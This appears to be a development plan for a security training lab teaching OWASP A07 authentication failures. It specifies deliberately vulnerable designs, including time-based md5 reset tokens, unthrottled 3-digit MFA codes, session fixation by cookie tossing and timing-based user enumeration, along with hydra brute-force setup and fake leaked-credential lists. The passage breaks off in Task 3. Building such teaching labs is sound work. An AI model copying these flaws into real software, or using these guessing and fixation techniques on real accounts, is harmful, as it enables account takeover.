# A07 Identification and Authentication Failures implementation plan

> **For agentic workers:** REQUIRED SUB-SKILL: Use superpowers:subagent-driven-development (recommended) or superpowers:executing-plans to implement this plan task-by-task. Steps use checkbox (`- [ ]`) syntax for tracking.

**Goal:** Every variant in the spec's A07 catalogue is a live lesson. Each one is a realistic sign-in,
session or recovery feature of the Nordvik customer portal or the staff intranet's new single sign-on,
with Vulnerable, Naive-fix and Fixed modes, a five-step lesson in `content/A07/`, stack tests and
browser case rows. Guessing attacks stay small and bounded, and the timing lesson is proven with
statistics, not a single request.

**Architecture:**
- **Shared infrastructure comes first (Tasks 1–5):**
  - the attacker box: `hydra`, the A07 wordlists and leaked list, and four redirecting attacker
    pages for the fixation lessons (`phish/portal-sid`, `phish/portal-sid-issued`, `phish/sso`,
    `phish/sso-issued`);
  - a minimal **`mail` service**: an internal mail catcher with per-mailbox sign-in, so reset links
    and sign-in codes are really delivered (ruling R2);
  - portal plumbing: new tables, a mailer, sign-in and gate seams on `createPortal`, a session
    transport for URL sessions, test helpers;
  - intranet plumbing: a staff **single sign-on** (`sso/login`) for the A07 intranet variants, PHP
    sessions, file counters for throttling, staff accounts;
  - the victim bot: Henrik (staff) on the intranet, and an "opens the attacker's link" action for
    Erik and Henrik.
- **Variants.** Eight go on the portal (TypeScript), three on the intranet (PHP). Layout as in A01:
  `targets/<system>/src/variants/<id>/{<feature>.<ext>,vulnerable.<ext>,naive.<ext>,fixed.<ext>}`.
  The feature file holds the page and its safe parts; **the deciding code is in the mode files**, so
  the Fix diff is the lesson.
- **No new published port, no new network, no new capability.** One new internal service (`mail`, on
  `nordvik` only). The gateway does not change.

**Tech Stack:**
- Express 5 on Node 24 with Postgres 17 (the portal, and the new `mail` service without a database);
- PHP 8.3 with Apache and native PHP sessions (the intranet);
- Python 3 `http.server` (the collector);
- Playwright Chromium (the victim bot);
- `hydra` (new, Kali repository) and `ffuf` (already installed);
- `node:test` stack tests, and Playwright browser tests.

**Spec:**
- [the main design](../specs/2026-11-27-owasptop10-design.md): the A07 catalogue; Architecture
  (`portal`: "auth, sessions"; `intranet`; `attacker` with `hydra`; `victim`; `mail`: "Nordvik's
  mailboxes (reset emails, phishing)"); Testing ("hydra" runs from the attacker container);
- [the realistic-victim amendment](../specs/2026-11-28-realistic-victim-design.md);
- model plan: [A01 Broken Access Control](2026-11-28-a01-access-control.md), and its ledger's
  lessons learned (turned into the Global Constraints below).

**Variants (id → target, feature, `entry`, lesson, `order`).**

| # | id | target | feature | `entry` | lesson (`content/A07/…`) | order |
|---|---|---|---|---|---|---|
| 1 | `brute-force-hydra` | intranet | staff sign-in `sso/login` | `sso/login` | `brute-force/hydra.md` | 10 |
| 2 | `credential-stuffing` | portal | customer sign-in | `login` | `credential-stuffing/leaked-list.md` | 20 |
| 3 | `password-spraying` | intranet | staff sign-in `sso/login` | `sso/login` | `password-spraying/one-password.md` | 30 |
| 4 | `user-enum-messages` | portal | sign-in and "Forgot your password?" | `login` | `user-enumeration/error-messages.md` | 40 |
| 5 | `user-enum-timing` | portal | sign-in with a failure delay | `login` | `user-enumeration/response-timing.md` | 50 |
| 6 | `session-fixation` | intranet | staff sign-in, PHP sessions | `sso/login` | `session-management/fixation.md` | 60 |
| 7 | `session-logout` | portal | "Keep me signed in" and Sign out | `login` | `session-management/logout.md` | 70 |
| 8 | `session-id-in-url` | portal | cookie-free sessions for the Nordvik app | `login` | `session-management/id-in-url.md` | 80 |
| 9 | `predictable-reset-token` | portal | reset by emailed link | `reset` | `password-reset/predictable-token.md` | 90 |
| 10 | `mfa-code-brute-force` | portal | two-step sign-in, emailed code | `login` | `mfa/code-brute-force.md` | 100 |
| 11 | `mfa-step-skipped` | portal | two-step sign-in, emailed code | `login` | `mfa/step-skipped.md` | 110 |

**People.**
- Portal: the victim is `erik.lund` (`lingonberry-2021`); the attacker's own customer account is
  `anna.berg` (`midsommar-pole-7`); the stuffing hits are `sofia.nyman` and `lars.holm` (their seeded
  passwords, reused on a breached forum). All are the existing seed.
- Intranet: the victim bot is `henrik.dahl` (Systems administrator); the brute-force target is
  `linnea.forsberg` (`Kanelbulle1`); the spraying hit is `mattias.holmgren` (`Vinter2021!`). All staff
  come from `targets/intranet/data/employees.php`.

The paused A03 lessons stay paused, and their backlog items are kept.

---

## Global Constraints

**Controller rulings (fixed for this plan)**

- **R1. Placement.** The portal is the customer sign-in, with sessions and password reset, so it
  gets stuffing, both enumerations, the three session lessons that need its session store (logout,
  URL sessions), the reset token and both MFA lessons. The intranet gets a staff single sign-on and
  the lessons a company SSO is known for: brute force, password spraying against the staff
  directory, and PHP session fixation. Spraying needs many accounts; the intranet has twelve staff,
  while adding portal customers would break A01's "five customers" assertions.
- **R2. Mail is a minimal internal mail catcher (`mail`), not a Victim-pane page.**
  - The facts: there is no mail service; the portal's reset code is only stored in Postgres. The
    reset-token lesson needs the attacker to read *her own* reset email (to learn the generator),
    and Erik's sign-in codes must really be sent somewhere the attacker cannot read.
  - The ruling:
    - a new `mail` service (`mail/`, a Node workspace), on `nordvik` only at fixed `10.68.0.15:8025`,
      locked like a target, resettable, no published port, no gateway change;
    - intake `POST /api/messages` (JSON) only from the portal's address `10.68.0.12` (`MAIL_SENDERS`);
    - each mailbox has its own demo password (a webmail sign-in), so the attacker box can read Anna's
      mailbox and not Erik's, as at a real mail provider;
    - messages live in memory, newest first, at most 50 per mailbox; Reset clears them (the portal's
      `resetWith` gains `mail`).
  - Showing a mailbox in the Victim pane would need a new published port (MAIL_PORT) and a gateway
    block: left out of A07, recorded in the backlog with the existing `mail` item.
  - The portal's built-in reset (the 6-digit code) now really mails its code too (realism; the
    existing tests keep reading codes from Postgres).
- **R3. `hydra` is added; it is not installed today.** `attacker/Dockerfile`'s apt list gains
  `hydra`. Before writing any hydra fence, print `hydra -U http-post-form` in the box and use its
  syntax. Every hydra fence uses `-I` (ignore the restore file) and a **success** condition on the
  303's `Location` header (`S=Location`, or what `-U` documents), never a failure string: a throttled
  answer must count as a failure, not as a found password.
- **R4. Wordlists are small, self-authored, in the repo, fake.** In `attacker/wordlists/` (copied to
  `/opt/wordlists`, `0444`):
  - `a07-passwords.txt`: 40 lines; `Kanelbulle1` is line 23, `Vinter2021!` line 30; no other seeded
    secret appears in it;
  - `a07-forwarded.txt`: `203.0.113.1` … `203.0.113.40` (TEST-NET-3, documentation addresses);
  - `a07-staff.txt`: the twelve staff usernames in directory order (`mattias.holmgren` is 10th), then
    `johan.ek` and `karin.lund` (people who left);
  - `fjallgear-leak.txt`: 40 `user:pass` lines "from the Fjallgear outdoor forum breach";
    `sofia.nyman:cloudberry-jam-3` is line 27, `lars.holm:northern-lights-9` line 34, and
    `erik.lund:lingon-2019` (an old password) line 9; the rest are made-up people;
  - `a07-customers.txt` (30 usernames, the five real ones among them) and `a07-emails.txt` (the same
    30 at `@nordvik.example`);
  - `codes-3.txt`: `000` … `999`.
  - Every seeded or listed secret line carries `secret-scan:allow` where the scanner needs it (run
    the pre-commit hook; don't bypass it).
- **R5. The timing difference is deliberate and bounded.**
  - `FAIL_DELAY_MS = 200`: after a wrong password *for a known customer*, Vulnerable waits 200 ms
    ("slow guessing down"). An unknown username answers at once. That is the leak.
  - Naive adds a random 0–200 ms wait to the unknown branch only ("jitter").
  - Fixed does the same work for every failure: one constant-work query against a dummy bcrypt hash
    of the seed's cost when the username is unknown, then the same 200 ms wait.
  - Stack tests: a warm-up request first and discarded; statistics only, over 12 samples per
    username, requests sequential, the test file alone (the stack tier already runs one file at a
    time). The thresholds are in Task 11.
- **R6. Guessing stays small.** No fence or test sends more than about 1,000 requests to one target.
  - Intranet (`mem_limit: 256m`, `pids_limit: 128`): hydra and ffuf run with `-t 4`; bcrypt cost 10
    per verify; at most 40 attempts per run.
  - MFA: Vulnerable and Naive codes have **3 digits** (`000`–`999`); Fixed issues 6. The lesson says
    so plainly: the limit, not the length, is the fix; six digits without a limit is minutes, not
    years. Naive's bypass signs in again every 5 guesses: at most 200 sign-ins.
  - Reset-token candidates: Vulnerable at most 5 (±2 s); Naive's sandwich window at most 300 ms, and
    the fence prints nothing (asks to run again) when it is wider.
- **R7. Cookies and ports.** As A01's R1: every `127.0.0.1` port is the same site, and RFC 6265 cookies
  "do not provide isolation by port". So the attacker's page on 8091 can set a cookie that the
  intranet on 8083 receives (cookie tossing, as from a sibling subdomain). The fixation lessons use
  this and say so; the lessons name the real-world equivalent (a taken-over `*.nordvik.example`).
- **R8. The predictable token.** Vulnerable: `md5("<username>:<unix seconds>")`. Naive:
  `md5("<username>:<Date.now() ms>")`, beaten by a **sandwich** (Anna, Erik, Anna, back to back; Anna's
  two tokens bound Erik's millisecond). Fixed: `randomBytes(32).toString("hex")`, stored as its
  SHA-256, single use, 15 minutes. The attacker learns the server's time from its `Date` header.
- **R9. Per-mode state.** Every new table row carries `scope = '<variant>/<mode>'`, and every intranet
  counter file is named by variant and mode, so one mode's lockouts, codes or tokens never decide
  another mode's test.
- **R10. Overlaps with later categories.** The spec also lists "predictable reset token" under A02 and
  "unlimited OTP attempts" under A04. A07 owns both flows here; the backlog notes that the A02 and A04
  plans pick other angles (a non-crypto PRNG in another feature; OTP by design in a checkout).
- **R11. No version bump:** numbering waits for the owner (A03 lessons are paused).

**File layout and naming**
- Portal: `targets/portal/src/variants/<id>/…`, registered in `variants/index.ts`; a mode file exports
  `vulnerable`, `naive` or `fixed: ModeFactory`; a shared file must not start with a mode name.
- Intranet: `targets/intranet/src/variants/<id>/…`, registered in `src/variants.php`.
- Lessons: front matter `category: A07`, `target`, `entry`, `modes: vulnerable, naive, fixed`,
  `order`, `source: <system>/src/variants/<id>`, and:
  - brute force CWE-307, `Authentication_Cheat_Sheet.html`;
  - credential stuffing CWE-307, `Credential_Stuffing_Prevention_Cheat_Sheet.html`;
  - password spraying CWE-521, `Authentication_Cheat_Sheet.html`;
  - user enumeration (both) CWE-204 and CWE-208, `Authentication_Cheat_Sheet.html`;
  - session fixation CWE-384, logout CWE-613, session ID in the URL CWE-598, all
    `Session_Management_Cheat_Sheet.html`;
  - predictable reset token CWE-640, `Forgot_Password_Cheat_Sheet.html`;
  - MFA brute force CWE-307, MFA skipped CWE-288, `Multifactor_Authentication_Cheat_Sheet.html`;
  - `vulnerability` names: "Brute force", "Credential stuffing", "Password spraying", "User
    enumeration", "Session management", "Password reset", "Multi-factor authentication".
- Tests: stack `test/stack/a07-<id>.test.ts`; browser one table, `test/browser/a07-authentication.spec.ts`;
  infrastructure `test/stack/mail.test.ts`, `test/stack/sso.test.ts`, `test/unit/a07-wordlists.test.ts`.

**Vulnerable-on-purpose marking** (as in A01)
- The first line of every `vulnerable.*` and `naive.*` is `// VULNERABLE ON PURPOSE: A07 <id>` (PHP:
  the first line after `<?php`); the next line says what is wrong, and in naive what the bypass is.
- Each vulnerable line ends with `// nosemgrep: <rule-id> -- intentional demo vulnerability` when
  Semgrep reports one (check with `--disable-nosem`), else the bare form. `fixed.*` carries none.
- Every file goes in `.claude-standards` under "Intentional vulnerabilities" (a new "A07" heading).

**Lessons learned from A01 (rules here)**
- **The deciding code lives in the mode files.** A throttle, a token generator, a gate, a session
  rotation: the line that differs is in `vulnerable.*` / `naive.*` / `fixed.*`. Why fence-quotes that
  flawed line (the `lesson-quotes` unit test checks it byte for byte), and the Fix step's diff shows it.
- **All modes share one database and one intranet `/tmp`.** When an attack changes data (a password, a
  lockout), the Demo says "Reset the customer portal first" (or "the intranet") before the Naive part
  and before Fixed, and every stack test resets in `beforeEach`.
- **Every part, Fixed included, has its own ready-made one-line fences.** One cookie jar per mode:
  `~/vulnerable.jar`, `~/naive.jar`, `~/fixed.jar` (plus `~/stolen-<mode>.jar` and `~/mail.jar` where a
  lesson needs them). No "repeat with fixed" prose.
- **Stack tests use the order-based `traceCursor`**, close cursors in `afterEach`
  (`closeTraceCursors`), and run one file at a time: the victim bot does one run at a time.
- **Browser rows prove things through page assertions** (the landing page, a field, a status line),
  not trace regexes that could match an older event. A trace line a row needs carries a unique marker.
- **Refusal pages never carry tokens.** A refusal (wrong code, expired form, lockout, invalid link) is
  a page without the form and without any hidden token; it links back to the start instead.
- **Matched text avoids apostrophes.** Every message a test or a tool matches is written without one
  (e.g. "No customer with that username.", "Wrong staff ID or password.").
- **PHP regexes anchored with `$` need `/D`.**
- **Handlers read only their intended parameters** (`field(req, name)` for named fields; no spreading
  of `req.body` or `$_POST`).
- **Attacker pages come from the shared list** in `packages/trace/src/attacker-pages.ts`; the collector's
  table must say the same (the existing unit test compares them).
- **Victim-bot fences act on the lesson's own target** (the action's `target` equals the lesson's).
- A fence's text must be valid under every mode (`followMode`); no fence hard-codes an `Origin`.

**It has to feel real / fits the pane**
- An exploit lands on a real page: "Welcome back, erik.lund" on his invoices; Erik's Account page with
  his refund IBAN; the intranet directory with "Signed in as henrik.dahl · Systems administrator" in
  the top bar; hydra's own `login: … password: …` line; Anna's real reset email in her mailbox.
- Refusals are the app's own pages with a real status: 429 for throttling and lockouts, 200 for a wrong
  password (as today), 400 for a missing field.
- Every new page fits the Victim pane at 1280×800 and 1920×950. Inputs follow CLAUDE.md (QUIET
  attributes, `autocomplete="off"`, `type="text" class="masked"` for passwords and codes).
- Portal and intranet pages keep `/static/frame.js`, `data-presenter-origin` and no inline scripts.
- `attacker-terminal` fences are one line, reach `http://portal:3000`, `http://intranet:8080` and
  `http://mail:8025`, and parse with `python3 -c`, `awk`, `grep -o` (no `jq`).

**Trace**
- `sql` for every query a mode runs (`traceSql`); `session` events for session lifecycles, showing only
  the first 8 characters of a token (`session: started 3f9c1a2b…`, `adopted`, `rotated`, `destroyed`,
  `restored from remember-me`); `note` for every decision (`throttle: 5 failures for linnea.forsberg in
  15 min → refused`, `code check: attempt 3 of 5`, `failure delay: 200 ms (known customer)`,
  `mail to anna.berg@nordvik.example: Reset your Nordvik password`).

---

## Review Focus

1. **A timing test that passes or fails by load.** Under a busy CI runner a single slow request can
   flip one comparison.
   - Owner: Task 11. Every timing assertion is a statistic over 12 samples after one discarded
     warm-up, with the thresholds in Task 11, and the test logs the medians and means it saw so a
     failure is diagnosable.
2. **A brute-force tool's false positive.** hydra reports any response that lacks a failure string
   as a hit, so a throttled 429 would "find" every remaining password.
   - Owners: Tasks 6, 7, 8. The tests assert hydra's output names exactly one `login:`/`password:`
     pair (or none on Naive/Fixed), and on Naive and Fixed that the 429 answers counted as failures.
3. **A lockout or code left over from another mode or test.** A Fixed test that "fails" only because
   Vulnerable's run already locked the account proves nothing.
   - Owners: Tasks 4, 6, 8, 15. Counters and rows are scoped per mode (R9), cleared in `beforeEach`,
     and each Fixed test asserts the **correct** secret is refused *after* the limit (the right
     password, or the right code read from Postgres), and accepted before it in a fresh state.
4. **A fixation that works for the wrong reason.** The browser may already hold a session cookie for
   the path, or the bot may carry one from a former run.
   - Owners: Tasks 11, 13. The test asserts the victim's signed-in session id **equals** the planted
     one (the `session` trace note's 8-character prefix, and the replay's page), and on Fixed that the
     id after sign-in differs from the planted one.
5. **Mail that arrives late or in the wrong order.** The reset and code lessons read the newest
   message, and the sandwich needs Anna's two tokens in order.
   - Owners: Tasks 2, 14. The portal awaits the mail intake (1 s cap) before it answers, the inbox is
     newest first with a stable order for equal times, and the tests grep by the mode's path in the
     link so another mode's mail never matches.

---

### Task 1: Attacker box: hydra, the A07 wordlists, and four redirecting attacker pages

**Files:**
- Modify:
  - `attacker/Dockerfile` (`hydra` joins the apt list);
  - `attacker/collector.py` (the redirect pages; `PORTAL_PORT`, `INTRANET_PORT`);
  - `packages/trace/src/attacker-pages.ts` (four pages, `pagesMatching`);
  - `docker-compose.yml` (attacker env `INTRANET_PORT: ${INTRANET_PORT:-8083}`).
- Create: `attacker/wordlists/{a07-passwords.txt,a07-forwarded.txt,a07-staff.txt,fjallgear-leak.txt,a07-customers.txt,a07-emails.txt,codes-3.txt}`.
- Test: `test/unit/attacker-pages.test.ts`, `test/unit/a07-wordlists.test.ts` (new),
  `test/stack/attacker-pages.test.ts`.

**Interfaces:**
- `attacker-pages.ts`:
  - `ATTACKER_PAGES` gains `"phish/portal-sid"`, `"phish/portal-sid-issued"`, `"phish/sso"`,
    `"phish/sso-issued"`;
  - `export function pagesMatching(prefix: string): RegExp`: exactly the listed pages starting with
    `prefix`, anchored (`pagesMatching("phish/sso")` matches `phish/sso` and `phish/sso-issued` only).
- `collector.py`: the redirect pages are `PAGES` entries of kind `redirect`, handled in code (no
  file), with these constants:
  - `PORTAL_SID = "a7" * 32` and `SSO_SID = "fixatedbyattacker7a7a7a7a7a7a7a7"`;
  - `GET /phish/portal-sid/<mode>` → `303 Location: http://127.0.0.1:<PORTAL_PORT>/v/session-id-in-url/<mode>/login?sid=<PORTAL_SID>`,
    log `fixation: sid=<PORTAL_SID>`;
  - `GET /phish/portal-sid-issued/<mode>` → the collector asks `http://portal:3000/v/session-id-in-url/<mode>/login`
    without following redirects, takes `sid` from its `Location` (`^[0-9a-f]{64}$`), logs
    `fixation: sid=<sid>`, then the same 303 with that `sid`. No `sid` → 502 with the plain body
    "The page could not be loaded." and no `fixation:` line;
  - `GET /phish/sso/<mode>` → `Set-Cookie: NORDVIK_SSO=<SSO_SID>; Path=/v/session-fixation/<mode>/; SameSite=Lax`
    and `303 Location: http://127.0.0.1:<INTRANET_PORT>/v/session-fixation/<mode>/sso/login`, log
    `fixation: NORDVIK_SSO=<SSO_SID>`;
  - `GET /phish/sso-issued/<mode>` → asks `http://intranet:8080/v/session-fixation/<mode>/sso/login`,
    takes `NORDVIK_SSO` from its `Set-Cookie` (`^[A-Za-z0-9,-]{22,128}$`), logs and tosses that value.
  - Upstream requests: 3 s timeout, response body ignored, no request value reaches the upstream URL
    except the validated mode.
- Wordlists: exactly as R4.

- [ ] **Step 1: Failing tests.**
  - `a07-wordlists` (unit):
    - line counts (40, 40, 14, 40, 30, 30, 1000);
    - `Kanelbulle1` is line 23 and `Vinter2021!` line 30 of `a07-passwords.txt`;
    - `mattias.holmgren` is line 10 of `a07-staff.txt`;
    - the leak's lines 9, 27 and 34 are as R4, and every line matches `^[a-z.]{3,40}:[^\s:]{4,40}$`;
    - no seeded secret other than those three appears in any list (compare with the seed constants
      of Tasks 3 and 4).
  - `attacker-pages` (unit): the collector's table lists the four new pages; `pagesMatching("phish/sso")`
    refuses `phish/sso-x` and `phish/portal-sid`.
  - `attacker-pages.test.ts`:
    - "a chosen-sid link sends Erik to the portal with the attacker's sid" (`/phish/portal-sid/naive`
      → 303, `Location` as above, the log line);
    - "a chosen SSO cookie is tossed for the intranet's mode path" (the `Set-Cookie` and `Location`
      of `/phish/sso/fixed`);
    - "unknown pages and modes stay 404" (`/phish/sso/admin`, `/phish/sso-x/naive`);
    - "the issued pages log the id the target issued": `todo` until Tasks 11 and 13 flip it;
    - "hydra and the A07 wordlists are on the attacker box"
      (`inAttacker(["hydra -h | head -1 && wc -l < /opt/wordlists/codes-3.txt"])` → `Hydra`, `1000`).
- [ ] **Step 2:** `npm test` → FAIL; `docker compose up -d --build --wait attacker gateway && node --test test/stack/attacker-pages.test.ts` → FAIL.
- [ ] **Step 3: Implement.** Print `hydra -U http-post-form` in the built box and record its
  success-condition syntax in a comment next to the `hydra` package in `attacker/Dockerfile` (R3); every
  later hydra fence uses exactly that form.
- [ ] **Step 4:** the same commands, plus `node --test test/stack/collector.test.ts test/stack/gateway.test.ts` → PASS.
- [ ] **Step 5: Commit** "Attacker box for A07: hydra, small wordlists and a leaked list, redirecting
  fixation pages".

### Task 2: The `mail` service: an internal mail catcher with per-mailbox sign-in

**Files:**
- Create:
  - `mail/package.json` (workspace `mail`, express), `mail/Dockerfile`, `mail/src/server.ts`,
    `mail/src/store.ts`, `mail/src/views.ts`, `mail/src/mailboxes.ts`, `mail/src/public/mail.css`;
  - `test/stack/mail.test.ts`, `test/unit/mail-store.test.ts`.
- Modify:
  - `package.json` (workspaces gain `mail`), every Dockerfile that copies the workspaces'
    `package.json` files (the lockfile must stay valid: presenter, shop, portal, resetter, victim);
  - `docker-compose.yml` (the `mail` service; portal env `MAIL_URL: http://10.68.0.15:8025/api/messages`);
  - `presenter/src/config.ts` (the portal's `resetWith: ["postgres", "mail"]`);
  - `test/containment/compose-config.test.ts` and `test/stack/containment-runtime.test.ts`;
  - `.github/dependabot.yml` (the `mail` Dockerfile directory).

**Interfaces:**
- Compose: `mail` uses `*locked`, `user: "node"`, label `nordvik.resettable: "true"`, `nordvik` only at
  `ipv4_address: 10.68.0.15`, `mem_limit: 128m`, `pids_limit: 64`, env `MAIL_LISTEN: 10.68.0.15:8025`,
  `MAIL_SENDERS: 10.68.0.12`, `PORTAL_PORT`, a healthcheck on `GET /healthz`. No `ports`.
- `mailboxes.ts`: `export const MAILBOXES: Record<string, string>`, address → demo secret, for the five
  portal customers: `<username>@nordvik.example` → `<first name>-mail-demo-only` (`admin-mail-demo-only`,
  `erik-mail-demo-only`, `anna-mail-demo-only`, `sofia-mail-demo-only`, `lars-mail-demo-only`), each line
  `// secret-scan:allow`.
- `store.ts`:
  ```ts
  export interface Message { id: string; from: string; to: string; subject: string; text: string; at: number }
  export interface Store { add(m: Omit<Message, "id" | "at">): Message | undefined; inbox(address: string, limit?: number): Message[] }
  export function createStore(perMailbox = 50): Store // newest first; equal `at` keeps arrival order; unknown `to` is dropped (undefined)
  ```
- `server.ts`:
  - `POST /api/messages`: only from an address in `MAIL_SENDERS` (the socket's, `::ffff:` stripped),
    else 403; JSON `{from, to, subject, text}`, strings, `subject` ≤ 200 and `text` ≤ 4000 characters,
    else 400; 202 either way for a valid body (unknown recipients are dropped silently);
  - `GET /login?address=`, `POST /login` (fields `address`, `secret`; constant-time compare; wrong →
    the page again with "Wrong address or password." and no session), `POST /logout`;
  - `GET /`: the signed-in mailbox, its latest 10 messages in full (subject, from, time as
    `YYYY-MM-DD HH:MM:SS` UTC, the text escaped; `http://127.0.0.1:<PORTAL_PORT>/` URLs become links);
    no session → 303 `login`;
  - sessions: an opaque token in `nordvik_mail_session` (HttpOnly, SameSite=Lax, Path=/), in memory,
    capped at 200;
  - light pages titled "Fjordpost Mail" (the customers' mail provider), QUIET inputs,
    `frame-ancestors 'none'` (it is never framed in A07).
- Portal side (in Task 3): `targets/portal/src/mailer.ts` posts to `MAIL_URL`.

- [ ] **Step 1: Failing tests.**
  - `mail-store` (unit): newest first; cap of 50 per mailbox; an unknown recipient is dropped; two
    messages with the same `at` keep their arrival order.
  - Static containment: `mail` is locked, resettable, non-root, on `nordvik` only at `10.68.0.15`
    (below `.128`), has no `ports` and no `cap_add`.
  - `mail.test.ts` (each runs from the attacker box with `inAttacker`, or `compose exec`):
    - "only the portal may post mail" (from the attacker box: 403);
    - "the portal's mail reaches the mailbox, and only its owner reads it" (post a message from the
      portal container with `compose exec portal node -e fetch(…)`, then Anna's sign-in sees it and
      Erik's secret on Anna's address is refused);
    - "a mailbox without a session is a sign-in page".
  - `containment-runtime`: from `mail`, the internet, the host and `10.68.0.10:8080` are unreachable.
- [ ] **Step 2:** `npm test && npm run test:containment` → FAIL; `docker compose up -d --build --wait mail && node --test test/stack/mail.test.ts` → FAIL.
- [ ] **Step 3: Implement.**
- [ ] **Step 4:** the same → PASS; `node --test test/stack/containment-runtime.test.ts` → PASS.
- [ ] **Step 5: Commit** "A mail catcher on the Nordvik network: real reset and sign-in emails, one
  mailbox per customer".

### Task 3: Portal plumbing for A07: tables, mailer, sign-in and gate seams, URL sessions, helpers

**Files:**
- Modify:
  - `targets/portal/db/init.sql`, `targets/portal/src/account.ts`, `targets/portal/src/session.ts`,
    `targets/portal/src/views.ts`;
  - `test/stack/helpers.ts`, `test/browser/victim-cases.ts`, `test/browser/a01-access-control.spec.ts`
    (imports the shared case type), `test/unit/lesson-quotes.test.ts`;
  - `.claude-standards` (an "A07" heading).
- Create: `targets/portal/src/mailer.ts`, `targets/portal/src/mfa.ts`,
  `test/browser/a07-authentication.spec.ts` (an empty table), `test/unit/portal-signin.test.ts`.
- Test: `test/stack/portal-app.test.ts`, `test/unit/portal-views.test.ts`.

**Interfaces:**
- `init.sql` (seed ids unchanged):
  ```sql
  CREATE TABLE mfa_codes (id SERIAL PRIMARY KEY, scope VARCHAR(80) NOT NULL, customer_id INT NOT NULL REFERENCES customers(id), code VARCHAR(6) NOT NULL, attempts INT NOT NULL DEFAULT 0, created_at TIMESTAMPTZ NOT NULL DEFAULT now(), used_at TIMESTAMPTZ);
  CREATE TABLE reset_tokens (id SERIAL PRIMARY KEY, scope VARCHAR(80) NOT NULL, customer_id INT NOT NULL REFERENCES customers(id), token VARCHAR(64) NOT NULL, created_at TIMESTAMPTZ NOT NULL DEFAULT now(), used_at TIMESTAMPTZ);
  CREATE TABLE remember_tokens (id SERIAL PRIMARY KEY, scope VARCHAR(80) NOT NULL, customer_id INT NOT NULL REFERENCES customers(id), token_hash CHAR(64) NOT NULL UNIQUE, created_at TIMESTAMPTZ NOT NULL DEFAULT now());
  ```
  Grants to `portal`: `SELECT, INSERT, UPDATE` on `mfa_codes` and `reset_tokens`, `SELECT, INSERT, DELETE`
  on `remember_tokens`, `USAGE` on their sequences.
- `mailer.ts`: `export function sendMail(ctx: TraceContext, m: { to: string; subject: string; text: string }): Promise<void>`.
  `from` is `Nordvik <no-reply@nordvik.example>`. It POSTs JSON to `MAIL_URL`, **awaits** it with a 1 s
  `AbortSignal.timeout`, never throws, and writes the note `mail to <to>: <subject>` (or
  `mail to <to> failed: <reason>`).
- `session.ts`:
  - `SessionUser` gains `stage?: "code"` (password checked, code not yet);
  - `Sessions` gains `createAnonymous(): string`, `issued(token: string): boolean`,
    `adopt(token: string, user: Omit<SessionUser, "csrf">): void` (sets the user on that token, creating
    the entry when it is unknown), `promote(token: string): void` (clears `stage`);
  - `export interface SessionTransport { read(req: Request): string | undefined; write(res: Response, base: string, token: string): void; clear(res: Response, base: string): void; carry?(token: string): string }`;
  - `export const cookieTransport: SessionTransport` (today's cookie functions).
- `account.ts`:
  ```ts
  export interface PortalUser { id: number; username: string; role: string; email: string }
  export interface SignInKit {
    deps: PortalDeps; sessions: Sessions; base: string;
    username: string; secret: string;                       // the form's `customer` and `secret`, read once
    check(): Promise<PortalUser | undefined>;               // LOGIN_SQL's check plus email, traced; LOGIN_SQL itself stays unchanged (A01 lessons quote it)
    lookup(): Promise<(PortalUser & { password_hash: string }) | undefined>; // by username only, traced
    start(user: PortalUser, opts?: { token?: string; stage?: "code" }): string; // a fresh token unless given (then adopt), written by the transport, `session` traced
    land(user: PortalUser): void;                           // 303 to the role's page (loginNext respected), `carry` appended
    refuse(message: string, opts?: { status?: number; form?: boolean }): void; // the login page; form:false = no form, a "Try again" link
  }
  export type SignIn = (req: Request, res: Response, kit: SignInKit) => Promise<void>;
  export type Gate = (user: SessionUser, req: Request) => boolean;
  ```
  `PortalOptions` gains:
  - `signIn?: SignIn` (default: `check`, then `start` + `land`, else `refuse(MESSAGES.invalid)`);
  - `loginFields?: (req: Request) => Safe` (extra fields inside the sign-in form);
  - `gate?: Gate` (`signedIn()` admits a session only when it passes; default `(u) => u.stage === undefined`);
  - `builtin?: { reset?: boolean; logout?: boolean }` (default both `true`; a lesson that owns the route
    turns it off);
  - `transport?: SessionTransport` (default `cookieTransport`);
  - `resetNotice?: (address: string, known: boolean) => { notice: string; stage: "ask" | "code" }`
    (default: the current neutral "If … is registered" notice and the code stage).
  `Portal` gains `transport` and `token(req): string | undefined`.
  The built-in reset mails its code: subject "Your Nordvik reset code", text "Your code is 123456. It is
  valid for 15 minutes." (only when the INSERT added a row).
- `views.ts`: `PortalNav.carry?: string` (e.g. `sid=<64 hex>`): appended (`?` or `&`) to every in-portal
  `href` and form `action` the views render; `loginPage(nav, message?, next?, extra?: Safe, form = true)`.
- `mfa.ts` (shared by the two MFA variants; safe code only):
  ```ts
  export const maskEmail: (email: string) => string               // "e•••@nordvik.example"
  export function issueCode(deps: PortalDeps, user: PortalUser, code: string): Promise<void> // INSERT mfa_codes (scope) + sendMail "Your Nordvik sign-in code" / "Your sign-in code is 417. It is valid for 10 minutes."
  export function liveCode(deps: PortalDeps, customerId: number): Promise<{ id: number; code: string; attempts: number } | undefined> // newest unused, < 10 min, this scope
  export function codePage(nav: PortalNav, p: { masked: string; digits: number; message?: string; form?: boolean }): string // "Enter the 3-digit code we emailed to e•••@…"; field `code`, QUIET, masked
  ```
- `helpers.ts`:
  - `A07_MAILBOXES` (the five secrets) and `resetA07Portal(): Promise<void>` = `resetA01Portal()`, then
    one `portalSql` call that empties `mfa_codes`, `reset_tokens`, `remember_tokens` and `password_resets`
    (it runs as `postgres`, so the portal role's missing DELETE grant doesn't matter);
  - `readMailbox(address: string, secret: string): Promise<string>`: the inbox HTML, fetched with curl
    in the attacker box (`inAttacker`);
  - `samples(n: number, fn: () => Promise<unknown>): Promise<number[]>` (one discarded warm-up, then
    `n` sequential timings in ms), `median(xs)`, `mean(xs)`.
- `victim-cases.ts`: the A01 spec's `A01Case` moves here as `TerminalCase` (`name`, `attacker`,
  `afterwards`); `openAttacker` with `address` set waits for `address` instead of the collector URL (a
  page that redirects at once).
- `lesson-quotes.test.ts`: `lessons("A07", dir)` for `brute-force`, `credential-stuffing`,
  `password-spraying`, `user-enumeration`, `session-management`, `password-reset`, `mfa`.

- [ ] **Step 1: Failing tests.**
  - `portal-app`:
    - "the A07 tables exist, are empty, and the portal role may not delete codes or tokens"
      (`DELETE FROM mfa_codes` as `portal` → `permission denied`);
    - "the plain reset mails its code to the customer" (`/app/reset` for Anna, then `readMailbox`
      shows the code that `password_resets` holds);
    - "resetA07Portal empties the A07 tables".
  - `portal-signin` (unit, with a stub `PortalDeps`):
    - the default gate refuses a `stage: "code"` session and admits a full one;
